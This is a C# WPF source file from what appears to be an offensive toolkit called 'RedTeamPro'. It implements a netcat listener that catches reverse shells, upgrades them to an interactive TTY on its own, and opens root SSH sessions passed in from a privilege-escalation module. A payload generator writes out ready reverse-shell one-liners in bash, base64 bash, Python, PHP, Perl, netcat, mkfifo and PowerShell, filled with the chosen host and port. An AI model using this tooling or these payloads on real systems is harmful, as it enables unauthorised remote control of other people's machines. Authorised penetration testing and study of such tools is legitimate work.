using System;
using System.Diagnostics;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Input;

namespace RedTeamPro.Views
{
    public partial class NetcatView : UserControl
    {
        private CancellationTokenSource? _cts;
        private Process? _ncProcess;
        private bool _connected;

        public NetcatView()
        {
            InitializeComponent();
            Loaded += (_, _) =>
            {
                var t = App.Config.Target;
                if (!string.IsNullOrEmpty(t)) TxtLhost.Text = t;
            };
        }

        private string Port  => TxtPort.Text.Trim().IfEmptyNc("4444");
        private string Lhost => TxtLhost.Text.Trim();
        private string Lport => TxtLport.Text.Trim().IfEmptyNc("4444");

        // ── Listener ──────────────────────────────────────────────────
        private async void BtnStart_Click(object sender, RoutedEventArgs e)
        {
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            var port = Port;

            TxtOutput.Text = $"[*] Iniciando listener en :{port}...\n\n";
            SetStatus($"Waiting on :{port}...");
            TxtListenerState.Text = $"● ACTIVE :{port}";
            MainWindow.Instance.SetListenerStatus(true, port);
            BtnStart.IsEnabled = false;

            try
            {
                while (!_cts.Token.IsCancellationRequested)
                {
                    _connected = false;

                    // Kill any leftover nc on this port before starting (WSL may keep the process alive)
                    try
                    {
                        await App.Wsl.RunAsync($"fuser -k {port}/tcp 2>/dev/null; sleep 0.3");
                    }
                    catch { }

                    var cmd = $"nc -lvnp {port} 2>&1";
                    AppendLine($"[CMD] {cmd}");

                    var (proc, completed) = App.Tools.StartInteractive(cmd, OnNcLine, _cts.Token);
                    _ncProcess = proc;

                    try   { await completed; }
                    catch (OperationCanceledException) { break; }
                    catch { break; }

                    _ncProcess = null;
                    _connected = false;
                    MainWindow.Instance.SetActiveShell(null);

                    if (_cts.Token.IsCancellationRequested) break;
                    AppendLine("\n[*] Sesión cerrada — reiniciando listener en 2s...\n");
                    await Task.Delay(2000, _cts.Token);
                }
            }
            catch (OperationCanceledException) { }
            finally
            {
                // Fire-and-forget fuser kill — avoids await-in-finally in async void
                _ = Task.Run(() => App.Wsl.RunAsync($"fuser -k {port}/tcp 2>/dev/null"));

                _ncProcess = null;
                _connected = false;
                MainWindow.Instance.SetActiveShell(null);
                MainWindow.Instance.ShellOutputTap = null;
                BtnStart.IsEnabled = true;
                TxtListenerState.Text = "";
                SetStatus("Listener stopped");
                MainWindow.Instance.SetListenerStatus(false);
            }
        }

        private void OnNcLine(string line)
        {
            AppendLine(line);

            // ShellOutputTap is safe: Instance is cached (no VerifyAccess), tap uses Dispatcher internally
            try { MainWindow.Instance.ShellOutputTap?.Invoke(line); } catch { }

            if (!_connected && line.Contains("connect to"))
            {
                _connected = true;
                Dispatcher.BeginInvoke(() =>
                {
                    // Register shell INSIDE Dispatcher so all MainWindow UI work stays on UI thread
                    MainWindow.Instance.SetActiveShell(_ncProcess);
                    SetStatus("CONNECTED — shell interactivo listo");
                    TxtListenerState.Text = "● SHELL ACTIVO";
                    TxtShellCmd.IsEnabled = true;
                    TxtShellCmd.Focus();

                    if (ChkAutoTty.IsChecked == true)
                        _ = RunAutoTtyAsync();
                });
            }
        }

        private async Task RunAutoTtyAsync()
        {
            // Give the shell a moment to stabilize
            await Task.Delay(600);
            AppendLine("\n[*] Auto TTY upgrade iniciando...");
            SendRaw("python3 -c 'import pty;pty.spawn(\"/bin/bash\")'");
            await Task.Delay(700);
            SendRaw("export TERM=xterm SHELL=bash");
            await Task.Delay(200);
            SendRaw("stty rows 50 cols 220");
            await Task.Delay(200);
            AppendLine("[*] TTY upgrade enviado — shell debería ser interactivo ahora\n");
        }

        private void BtnStop_Click(object sender, RoutedEventArgs e)
        {
            _cts?.Cancel();
        }

        // ── NC listener (called from PrivEsc reverse shell) ───────────
        public async Task StartNcListener(int port)
        {
            _cts?.Cancel();
            await Task.Delay(200);
            _cts = new CancellationTokenSource();
            _connected = false;

            Dispatcher.BeginInvoke(() =>
            {
                TxtOutput.Text = $"[*] Listener nc en :{port} — esperando root shell...\n\n";
                SetStatus($"Esperando root shell en :{port}...");
                TxtListenerState.Text = $"● WAITING ROOT :{port}";
                BtnStart.IsEnabled    = false;
                TxtShellCmd.IsEnabled = false;
            });

            var cmd = $"nc -lvnp {port} 2>&1";
            Dispatcher.BeginInvoke(() => AppendLine($"[CMD] {cmd}\n"));

            var (proc, completed) = App.Tools.StartInteractive(cmd, OnNcLine, _cts.Token);
            _ncProcess = proc;

            try   { await completed; }
            catch (OperationCanceledException) { }
            finally
            {
                _ncProcess = null; _connected = false;
                MainWindow.Instance.SetActiveShell(null);
                Dispatcher.BeginInvoke(() =>
                {
                    TxtListenerState.Text = "";
                    BtnStart.IsEnabled    = true;
                    TxtShellCmd.IsEnabled = false;
                    SetStatus("Listener detenido");
                    AppendLine("\n[*] Sesión cerrada.");
                });
            }
        }

        // ── SSH Root shell (called from PrivEsc when root is obtained) ─
        public async Task StartSshSession(string sshCmd, string label = "ROOT SHELL")
        {
            _cts?.Cancel();
            await Task.Delay(200);
            _cts = new CancellationTokenSource();
            _connected = false;

            Dispatcher.BeginInvoke(() =>
            {
                TxtOutput.Text = $"[*] Abriendo {label}...\n\n";
                TxtOutput.AppendText($"[CMD] {sshCmd}\n\n");
                SetStatus($"Conectando {label}...");
                TxtListenerState.Text = $"● {label}";
                BtnStart.IsEnabled = false;
                TxtShellCmd.IsEnabled = false;
            });

            var (proc, completed) = App.Tools.StartInteractive(sshCmd, line =>
            {
                AppendLine(line);
                try { MainWindow.Instance.ShellOutputTap?.Invoke(line); } catch { }
            }, _cts.Token);

            _ncProcess = proc;

            // SSH is connected immediately (no "connect to" line needed)
            _connected = true;
            Dispatcher.BeginInvoke(() =>
            {
                MainWindow.Instance.SetActiveShell(_ncProcess);
                SetStatus($"● {label} ACTIVO — escribe comandos abajo");
                TxtListenerState.Text = $"● {label}";
                TxtShellCmd.IsEnabled = true;
                TxtShellCmd.Focus();
            });

            try   { await completed; }
            catch (OperationCanceledException) { }
            finally
            {
                _ncProcess = null; _connected = false;
                MainWindow.Instance.SetActiveShell(null);
                Dispatcher.BeginInvoke(() =>
                {
                    TxtListenerState.Text = "";
                    BtnStart.IsEnabled    = true;
                    TxtShellCmd.IsEnabled = false;
                    SetStatus("Sesión cerrada");
                    AppendLine("\n[*] Sesión root cerrada.");
                });
            }
        }

        // ── Command input ─────────────────────────────────────────────
        private void TxtShellCmd_KeyDown(object sender, KeyEventArgs e)
        {
            if (e.Key == Key.Return)
            {
                BtnSend_Click(this, new RoutedEventArgs());
                e.Handled = true;
            }
            else if (e.Key == Key.C &&
                     (Keyboard.Modifiers & ModifierKeys.Control) == ModifierKeys.Control)
            {
                BtnCtrlC_Click(this, new RoutedEventArgs());
                e.Handled = true;
            }
        }

        private void BtnSend_Click(object sender, RoutedEventArgs e)
        {
            var cmd = TxtShellCmd.Text;
            if (string.IsNullOrEmpty(cmd)) return;
            TxtShellCmd.Text = "";
            SendRaw(cmd);
        }

        private void BtnCtrlC_Click(object sender, RoutedEventArgs e)
        {
            try
            {
                _ncProcess?.StandardInput.Write("\x03");
                AppendLine("[^C]");
            }
            catch { }
        }

        private void BtnManualTty_Click(object sender, RoutedEventArgs e)
        {
            _ = RunAutoTtyAsync();
        }

        private void SendRaw(string cmd)
        {
            try
            {
                _ncProcess?.StandardInput.WriteLine(cmd);
            }
            catch { AppendLine("[!] No hay proceso nc activo"); }
        }

        // ── Payloads ──────────────────────────────────────────────────
        private void BtnPayloads_Click(object sender, RoutedEventArgs e)
        {
            var h = Lhost; var p = Lport;
            var b64bash = Convert.ToBase64String(
                System.Text.Encoding.UTF8.GetBytes($"bash -i >& /dev/tcp/{h}/{p} 0>&1"));

            TxtOutput.Text = "";
            AppendOut($"# ════════ Reverse Shell Payloads — {h}:{p} ════════\n\n");
            AppendOut($"# Bash\nbash -i >& /dev/tcp/{h}/{p} 0>&1\n\n");
            AppendOut($"# Bash (base64)\nbash -c {{echo,{b64bash}}}|{{base64,-d}}|bash\n\n");
            AppendOut($"# sh\nsh -i >& /dev/tcp/{h}/{p} 0>&1\n\n");
            AppendOut($"# Python3\npython3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{h}\",{p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'\n\n");
            AppendOut($"# PHP\nphp -r '$s=fsockopen(\"{h}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'\n\n");
            AppendOut($"# Perl\nperl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'\n\n");
            AppendOut($"# nc (con -e)\nnc {h} {p} -e /bin/sh\n\n");
            AppendOut($"# nc (sin -e / mkfifo)\nrm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {h} {p} >/tmp/f\n\n");
            AppendOut($"# PowerShell\npowershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{h}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))-ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r+='PS '+(pwd).Path+'> ';$x=([text.encoding]::ASCII).GetBytes($r);$s.Write($x,0,$x.Length)}}\"\n\n");
            AppendOut("# ════════ TTY Upgrade ════════\n");
            AppendOut("python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n");
            AppendOut("export TERM=xterm SHELL=bash\n");
            AppendOut("stty rows 50 cols 220\n");
            SetStatus("Payloads generados");
        }

        private void BtnTty_Click(object sender, RoutedEventArgs e)
        {
            TxtOutput.Text = "";
            AppendOut("# ════════ TTY Upgrade Manual ════════\n\n");
            AppendOut("# Con Auto TTY activado esto se hace solo al conectar.\n");
            AppendOut("# Si necesitas hacerlo manualmente:\n\n");
            AppendOut("# 1. En la reverse shell recibida:\npython3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n\n");
            AppendOut("# 2. Clic en TTY ↑ (abajo a la derecha) o espera el auto-upgrade\n\n");
            AppendOut("# 3. Ajusta el tamaño del terminal remoto:\nexport TERM=xterm SHELL=bash\nstty rows 50 cols 220\n\n");
            AppendOut("# Alternativa con socat (TTY completo):\n");
            AppendOut("# Attacker: socat file:`tty`,raw,echo=0 tcp-listen:4444\n");
            AppendOut("# Target:   socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:LHOST:4444\n\n");
            AppendOut("# Alternativa con script:\nscript /dev/null -c bash\n");
        }

        // ── Helpers ───────────────────────────────────────────────────
        private void BtnClear_Click(object sender, RoutedEventArgs e)
        {
            TxtOutput.Text = "";
            SetStatus("Ready");
        }

        private void SetStatus(string s) => TxtStatus.Text = s;

        private void AppendLine(string l) =>
            Dispatcher.BeginInvoke(() => { TxtOutput.Text += l + "\n"; TxtOutput.ScrollToEnd(); });

        private void AppendOut(string l)
        {
            TxtOutput.Text += l;
            TxtOutput.ScrollToEnd();
        }

        // ── IA → Netcat: parse and pre-fill fields ───────────────────────
        public void LoadFromCommand(string cmd)
        {
            // nc -lvnp 4444  → listener mode
            var listenMatch = Regex.Match(cmd, @"nc\s+.*?-[a-z]*l[a-z]*\s+(?:-[a-z]+\s+)*(\d+)");
            if (!listenMatch.Success)
                listenMatch = Regex.Match(cmd, @"nc\s+(?:-\S+\s+)*(\d+)\s*$");
            if (!listenMatch.Success)
                listenMatch = Regex.Match(cmd, @"-p\s*(\d+)");
            if (listenMatch.Success) TxtPort.Text = listenMatch.Groups[1].Value;

            // nc HOST PORT  → connect mode
            var connectMatch = Regex.Match(cmd, @"nc\s+(\d[\d\.]+)\s+(\d+)");
            if (connectMatch.Success)
            {
                TxtLhost.Text = connectMatch.Groups[1].Value;
                TxtLport.Text = connectMatch.Groups[2].Value;
            }
        }
    }

    internal static class NcExtensions
    {
        public static string IfEmptyNc(this string s, string fallback) =>
            string.IsNullOrWhiteSpace(s) ? fallback : s;
    }
}
